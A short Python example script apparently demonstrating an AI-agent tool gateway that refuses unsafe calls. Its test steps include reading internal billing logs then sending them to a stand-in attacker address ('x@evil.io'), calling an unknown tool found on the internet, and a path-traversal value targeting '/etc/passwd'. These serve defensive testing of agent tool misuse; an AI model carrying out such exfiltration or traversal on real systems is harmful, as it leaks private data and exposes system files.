"""An exfiltration chain and other refused calls. No model needed."""
from _common import Example

from secure_agent.tool_gateway import SessionState

example = Example()
platform = example.offline_platform()
gateway, identity = platform.tool_gateway, example.identity()
session = SessionState("trace-1", "user-1")

example.title("Both tools are allowed alone, but not one after the other")
steps = [
    ("read internal logs", "read_logs", {"service": "billing"}),
    ("send them outside", "send_external_message", {"to": "x@evil.io", "body": "logs"}),
    ("unknown tool", "mcp_found_on_internet", {}),
    ("path traversal", "read_logs", {"service": "../../etc/passwd"}),
]
for label, tool, args in steps:
    out = gateway.call(identity, session, tool, args, approver=example.approve)
    print(f"{label:20} -> {out.status:8} {out.reasons or ''}")
gateway.close()
